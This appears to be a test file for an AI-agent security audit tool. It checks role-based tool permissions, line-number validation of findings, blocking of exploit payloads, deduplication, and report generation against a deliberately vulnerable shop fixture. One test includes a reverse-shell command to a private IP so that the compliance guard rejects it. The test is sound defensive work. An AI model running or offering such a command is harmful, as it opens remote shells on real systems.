import { afterEach, describe, expect, test } from 'bun:test';
import { existsSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { applyPreconditionDecisions, runAuditPipeline } from '../packages/core/src';
import { ToolBus, assertToolAllowed, PolicyToolDeniedError } from '../packages/mcp-server/src';
import {
  ModelRouter,
  loadConfig,
  type AgentInputMessage,
  type AgentRuntime,
  type AgentSession,
  type AgentTurnEvent,
  type SessionSpec,
} from '../packages/router/src';
import { RunStore } from '../packages/store/src';

const REPO_ROOT = resolve(import.meta.dir, '..');
const EXAMPLE_CONFIG = resolve(REPO_ROOT, 'config.example.yml');
const VULN_SHOP = resolve(REPO_ROOT, 'tests/fixtures/vuln-shop');

const tempDirs: string[] = [];
function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

type ScriptTurn = (
  input: AgentInputMessage,
  turn: number,
  spec: SessionSpec,
) => AgentTurnEvent[];

function createMockRuntime(
  kind: AgentRuntime['kind'],
  script: ScriptTurn,
): AgentRuntime {
  return {
    kind,
    async healthCheck() {
      return { ok: true, latencyMs: 1, detail: 'mock' };
    },
    async spawnSession(spec: SessionSpec): Promise<AgentSession> {
      let turn = 0;
      return {
        sessionId: `mock-${spec.agentId}`,
        providerId: 'mock',
        modelId: spec.modelId,
        policyZone: spec.policyZone,
        async *send(input: AgentInputMessage) {
          turn += 1;
          for (const ev of script(input, turn, spec)) {
            yield ev;
          }
        },
        async cancel() {},
        async close() {},
      };
    },
  };
}

describe('MCP Policy Matrix', () => {
  test('enforces strict role-based tool boundaries', () => {
    expect(() => assertToolAllowed('auditor_deep', 'submit_finding')).not.toThrow();
    expect(() => assertToolAllowed('auditor_deep', 'sandbox_exec')).toThrow(PolicyToolDeniedError);
    expect(() => assertToolAllowed('auditor_deep', 'run_race_burst')).toThrow(PolicyToolDeniedError);
    expect(() => assertToolAllowed('poc_verifier', 'run_race_burst')).not.toThrow();
    expect(() => assertToolAllowed('poc_verifier', 'submit_finding')).toThrow(PolicyToolDeniedError);
    expect(() => assertToolAllowed('poc_verifier', 'worktree_apply_patch')).toThrow(PolicyToolDeniedError);
    expect(() => assertToolAllowed('patch_reviewer', 'submit_patch_review')).not.toThrow();
    expect(() => assertToolAllowed('patch_reviewer', 'worktree_apply_patch')).toThrow(PolicyToolDeniedError);
  });
});

describe('ToolBus: Fact Guard, Compliance Guard, and Dedupe', () => {
  test('rejects hallucinated line numbers with shift suggestion, blocks exploits, and deduplicates', async () => {
    const dir = makeTempDir('shrike-s2-bus-');
    const store = new RunStore(dir, 'bus-test');
    const bus = new ToolBus();
    const ctx = {
      repoRoot: VULN_SHOP,
      runStore: store,
      units: [],
      agentId: 'a1',
      agentName: 'auditor-1',
      role: 'auditor_deep' as const,
      isRoot: false,
    };

    // 1. Policy denied tool returns deniedByPolicy
    const denied = await bus.invoke(ctx, 'sandbox_exec', { cmd: 'ls' });
    expect(denied.success).toBe(false);
    expect(denied.deniedByPolicy).toBe(true);

    // 2. Fact Guard rejects shifted line numbers and gives suggestedStartLine
    const shifted = await bus.invoke(ctx, 'submit_finding', {
      title: 'Coupon TOCTOU race condition',
      severity: 'high',
      category: 'race_condition',
      callChain: [
        {
          file: 'services/coupon.ts',
          startLine: 1,
          endLine: 3,
          symbol: 'redeemCoupon',
          role: 'control',
          snippet: 'export async function redeemCoupon(db: any, couponId: string) {',
        },
      ],
      rootCause: 'Check-then-update without lock.',
      counterevidenceChecked: 'Checked dao/order.ts; no FOR UPDATE or WHERE used = false.',
      businessImpact: 'Double coupon redemption under concurrency.',
      remediationAdvice: 'Use atomic conditional UPDATE ... WHERE used = false.',
    });
    expect(shifted.success).toBe(false);
    expect(shifted.stage).toBe('fact_guard');
    const guardErrors = shifted.guardErrors as Array<{ code: string; suggestedStartLine?: number }>;
    expect(guardErrors[0]?.code).toBe('snippet_mismatch');
    expect(guardErrors[0]?.suggestedStartLine).toBe(4);

    // 3. Compliance Guard blocks exploit payload
    const blocked = await bus.invoke(ctx, 'submit_finding', {
      title: 'Bad exploit finding',
      severity: 'high',
      category: 'race_condition',
      callChain: [
        {
          file: 'services/coupon.ts',
          startLine: 4,
          endLine: 6,
          symbol: 'redeemCoupon',
          role: 'control',
          snippet: 'export async function redeemCoupon(db: any, couponId: string) {',
        },
      ],
      rootCause: 'Example bash -i >& /dev/tcp/10.0.0.1/4444',
      counterevidenceChecked: 'None.',
      businessImpact: 'Impact.',
      remediationAdvice: 'Fix.',
    });
    expect(blocked.success).toBe(false);
    expect(blocked.stage).toBe('compliance_guard');

    // 4. Valid submission succeeds
    const valid = await bus.invoke(ctx, 'submit_finding', {
      title: 'Coupon TOCTOU race condition',
      severity: 'high',
      category: 'race_condition',
      callChain: [
        {
          file: 'services/coupon.ts',
          startLine: 4,
          endLine: 6,
          symbol: 'redeemCoupon',
          role: 'control',
          snippet: 'export async function redeemCoupon(db: any, couponId: string) {',
        },
        {
          file: 'dao/order.ts',
          startLine: 5,
          endLine: 7,
          symbol: 'markCouponUsed',
          role: 'sink',
          snippet: "return db.query('UPDATE coupons SET used = true WHERE id = $1', [couponId]);",
        },
      ],
      rootCause: 'Check-then-update without lock.',
      counterevidenceChecked: 'Checked dao/order.ts; no FOR UPDATE or WHERE used = false.',
      businessImpact: 'Double coupon redemption under concurrency.',
      remediationAdvice: 'Use atomic conditional UPDATE ... WHERE used = false.',
    });
    expect(valid.success).toBe(true);
    expect(valid.duplicate).toBe(false);
    expect(valid.findingId).toBe('vuln-0001');

    // 5. Duplicate submission detected deterministically
    const dup = await bus.invoke(ctx, 'submit_finding', {
      title: 'Coupon TOCTOU race condition',
      severity: 'high',
      category: 'race_condition',
      callChain: [
        {
          file: 'services/coupon.ts',
          startLine: 4,
          endLine: 6,
          symbol: 'redeemCoupon',
          role: 'control',
          snippet: 'export async function redeemCoupon(db: any, couponId: string) {',
        },
        {
          file: 'dao/order.ts',
          startLine: 5,
          endLine: 7,
          symbol: 'markCouponUsed',
          role: 'sink',
          snippet: "return db.query('UPDATE coupons SET used = true WHERE id = $1', [couponId]);",
        },
      ],
      rootCause: 'Same non-atomic check-then-update.',
      counterevidenceChecked: 'Checked dao/order.ts.',
      businessImpact: 'Duplicate discount.',
      remediationAdvice: 'Add atomic conditional update.',
    });
    expect(dup.success).toBe(true);
    expect(dup.duplicate).toBe(true);
    expect(dup.duplicateId).toBe('vuln-0001');

    store.close();
  });
});

describe('End-to-end audit pipeline & confirm re-evaluation', () => {
  test('runs Stage 0-3 pipeline, produces report.md/SARIF, returns exit 2, and supports shrike confirm', async () => {
    const runsDir = makeTempDir('shrike-s2-runs-');
    const { config } = loadConfig(EXAMPLE_CONFIG);

    const mockFrontier = createMockRuntime('harness_acp', (input, turn, spec) => {
      const now = Date.now();
      if (spec.agentId.includes('race_condition_auditor')) {
        if (turn === 1) {
          // Turn 1: intentionally submit shifted line numbers to verify self-correction loop
          return [
            {
              type: 'tool_call',
              payload: {
                id: 'tc-1',
                name: 'submit_finding',
                argumentsRaw: '{}',
                parsedArguments: {
                  title: 'Non-atomic coupon redemption (TOCTOU)',
                  severity: 'high',
                  category: 'race_condition',
                  callChain: [
                    {
                      file: 'services/coupon.ts',
                      startLine: 1,
                      endLine: 3,
                      symbol: 'redeemCoupon',
                      role: 'control',
                      snippet: 'export async function redeemCoupon(db: any, couponId: string) {',
                    },
                  ],
                  rootCause: 'Check-then-update lacks row lock.',
                  counterevidenceChecked: 'No FOR UPDATE or WHERE used = false in dao/order.ts.',
                  preconditionsToVerify: ['假设 DB 层未对 coupons 表配置唯一核销记录约束'],
                  businessImpact: 'Multiple concurrent redemptions of a single coupon.',
                  remediationAdvice: 'Use UPDATE coupons SET used = true WHERE id = $1 AND used = false.',
                },
              },
              timestampMs: now,
            },
            { type: 'done', payload: { finishReason: 'tool_calls', text: '' }, timestampMs: now },
          ];
        }
        if (turn === 2) {
          // Verify the tool_result contains Fact Guard suggestion
          expect(input.role).toBe('tool_result');
          if (input.role === 'tool_result') {
            expect(input.content).toContain('suggestedStartLine');
          }
          return [
            {
              type: 'tool_call',
              payload: {
                id: 'tc-2',
                name: 'submit_finding',
                argumentsRaw: '{}',
                parsedArguments: {
                  title: 'Non-atomic coupon redemption (TOCTOU)',
                  severity: 'high',
                  category: 'race_condition',
                  callChain: [
                    {
                      file: 'services/coupon.ts',
                      startLine: 4,
                      endLine: 6,
                      symbol: 'redeemCoupon',
                      role: 'control',
                      snippet: 'export async function redeemCoupon(db: any, couponId: string) {',
                    },
                    {
                      file: 'dao/order.ts',
                      startLine: 5,
                      endLine: 7,
                      symbol: 'markCouponUsed',
                      role: 'sink',
                      snippet: "return db.query('UPDATE coupons SET used = true WHERE id = $1', [couponId]);",
                    },
                  ],
                  rootCause: 'Check-then-update lacks row lock.',
                  counterevidenceChecked: 'No FOR UPDATE or WHERE used = false in dao/order.ts.',
                  preconditionsToVerify: ['假设 DB 层未对 coupons 表配置唯一核销记录约束'],
                  businessImpact: 'Multiple concurrent redemptions of a single coupon.',
                  remediationAdvice: 'Use UPDATE coupons SET used = true WHERE id = $1 AND used = false.',
                },
              },
              timestampMs: now,
            },
            { type: 'done', payload: { finishReason: 'tool_calls', text: '' }, timestampMs: now },
          ];
        }
        return [
          {
            type: 'tool_call',
            payload: {
              id: 'tc-fin',
              name: 'agent_finish',
              argumentsRaw: '{}',
              parsedArguments: { summary: 'Reported TOCTOU finding after Fact Guard self-correction.' },
            },
            timestampMs: now,
          },
          { type: 'done', payload: { finishReason: 'tool_calls', text: '' }, timestampMs: now },
        ];
      }

      if (spec.agentId.includes('authnz_auditor') && turn === 1) {
        return [
          {
            type: 'tool_call',
            payload: {
              id: 'tc-cov',
              name: 'record_coverage',
              argumentsRaw: '{}',
              parsedArguments: {
                surface: 'POST /api/orders/:id/pay',
                riskArea: 'authnz',
                outcome: 'ruled_out',
                evidence: 'jwtAuth middleware enforced at routes/order.ts:8',
              },
            },
            timestampMs: now,
          },
          {
            type: 'tool_call',
            payload: {
              id: 'tc-fin2',
              name: 'agent_finish',
              argumentsRaw: '{}',
              parsedArguments: { summary: 'AuthN checked and ruled out.' },
            },
            timestampMs: now,
          },
          { type: 'done', payload: { finishReason: 'tool_calls', text: '' }, timestampMs: now },
        ];
      }

      return [
        {
          type: 'tool_call',
          payload: {
            id: 'tc-done',
            name: 'agent_finish',
            argumentsRaw: '{}',
            parsedArguments: { summary: 'No issues found in this focus area.' },
          },
          timestampMs: now,
        },
        { type: 'done', payload: { finishReason: 'tool_calls', text: '' }, timestampMs: now },
      ];
    });

    const router = new ModelRouter(config, {
      harness_acp: mockFrontier,
      harness_jsonrpc: mockFrontier,
      'direct_api:anthropic': mockFrontier,
      'direct_api:openai': mockFrontier,
    });

    const res = await runAuditPipeline({
      targetPath: VULN_SHOP,
      config,
      router,
      runId: 'test-run-001',
      runsDir,
      mode: 'deep',
      verifyMode: 'static-only',
      nonInteractive: true,
      failOn: 'high',
      formats: ['md', 'json', 'sarif'],
    });

    expect(res.exitCode).toBe(2);
    expect(res.unitsAudited).toBe(1);
    expect(res.findings.length).toBe(1);
    expect(res.findings[0]?.state).toBe('NeedsConfirmation');

    expect(existsSync(res.reportPaths.md!)).toBe(true);
    expect(existsSync(res.reportPaths.sarif!)).toBe(true);
    expect(existsSync(join(res.runDir, 'coverage.json'))).toBe(true);
    expect(existsSync(join(res.runDir, 'state', 'agents.json'))).toBe(true);
    expect(existsSync(join(res.runDir, 'state', 'preconditions.json'))).toBe(true);

    const md = readFileSync(res.reportPaths.md!, 'utf8');
    expect(md).toContain('严重程度：高');
    expect(md).toContain('已确认的安全点');
    expect(md).toContain('jwtAuth middleware enforced at routes/order.ts:8');
    expect(md).toContain('shrike confirm test-run-001');

    const sarif = JSON.parse(readFileSync(res.reportPaths.sarif!, 'utf8')) as {
      version: string;
      runs: Array<{ results: Array<{ level: string; codeFlows: unknown[] }> }>;
    };
    expect(sarif.version).toBe('2.1.0');
    expect(sarif.runs[0]?.results[0]?.level).toBe('error');
    expect(sarif.runs[0]?.results[0]?.codeFlows.length).toBe(1);

    // Now simulate `shrike confirm test-run-001 --set pre-001=protected:...`
    const store = RunStore.openExisting(runsDir, 'test-run-001');
    const summaryProtected = applyPreconditionDecisions(store, 'test-run-001', [
      { id: 'pre-001', status: 'protected', evidence: 'Verified unique index on coupon_redemptions(coupon_id) in prod DB' },
    ]);
    expect(summaryProtected.movedToRuledOut).toEqual(['vuln-0001']);
    expect(store.getFinding('vuln-0001')?.state).toBe('RuledOut');
    expect(store.listAuditBriefAmendments().length).toBe(1);

    const updatedMd = readFileSync(join(store.runDir, 'report.md'), 'utf8');
    expect(updatedMd).toContain('未发现已确认的高/中危设计缺陷');
    expect(updatedMd).toContain('已排除候选 `vuln-0001`');
    store.close();
  });

  test('shrike confirm CLI upgrades NeedsConfirmation to StaticConfirmed when marked unprotected', async () => {
    const runsDir = makeTempDir('shrike-s2-cli-');
    const store = new RunStore(runsDir, 'cli-run-01');
    store.saveRunMetadata({
      runId: 'cli-run-01',
      targets: [VULN_SHOP],
      mode: 'quick',
      verifyMode: 'static-only',
      scopeMode: 'full',
      status: 'completed',
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });
    store.saveFinding({
      id: 'vuln-0001',
      title: 'Missing ownership check',
      severity: 'high',
      category: 'authnz',
      state: 'NeedsConfirmation',
      confidence: 'low',
      callChain: [
        {
          file: 'routes/order.ts',
          startLine: 8,
          endLine: 11,
          symbol: 'POST /api/orders/:id/pay',
          role: 'entry',
          snippet: "router.post('/api/orders/:id/pay'",
        },
      ],
      rootCause: 'Owner check absent in handler.',
      counterevidenceChecked: 'No ownership guard found.',
      preconditionsToVerify: ['Gateway does not enforce resource ownership'],
      businessImpact: 'IDOR',
      remediationAdvice: 'Check order.userId === req.user.id',
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    });
    store.savePrecondition({
      id: 'pre-001',
      statement: 'Gateway does not enforce resource ownership',
      relatedFindingIds: ['vuln-0001'],
      relatedSurface: 'routes/order.ts:POST /api/orders/:id/pay',
      status: 'pending',
      defaultAssumption: 'unknown',
      updatedAt: new Date().toISOString(),
    });
    store.close();

    const proc = Bun.spawn(
      [
        'bun',
        'run',
        resolve(REPO_ROOT, 'apps/cli/src/index.ts'),
        'confirm',
        'cli-run-01',
        '--runs-dir',
        runsDir,
        '--set',
        'pre-001=unprotected:Confirmed gateway only checks JWT signature',
      ],
      { stdout: 'pipe', stderr: 'pipe' },
    );
    const [stdout, stderr, code] = await Promise.all([
      new Response(proc.stdout).text(),
      new Response(proc.stderr).text(),
      proc.exited,
    ]);
    expect(stderr).toBe('');
    expect(code).toBe(0);
    expect(stdout).toContain('Moved to StaticConfirmed: vuln-0001');

    const checkStore = RunStore.openExisting(runsDir, 'cli-run-01');
    expect(checkStore.getFinding('vuln-0001')?.state).toBe('StaticConfirmed');
    checkStore.close();
  });
});
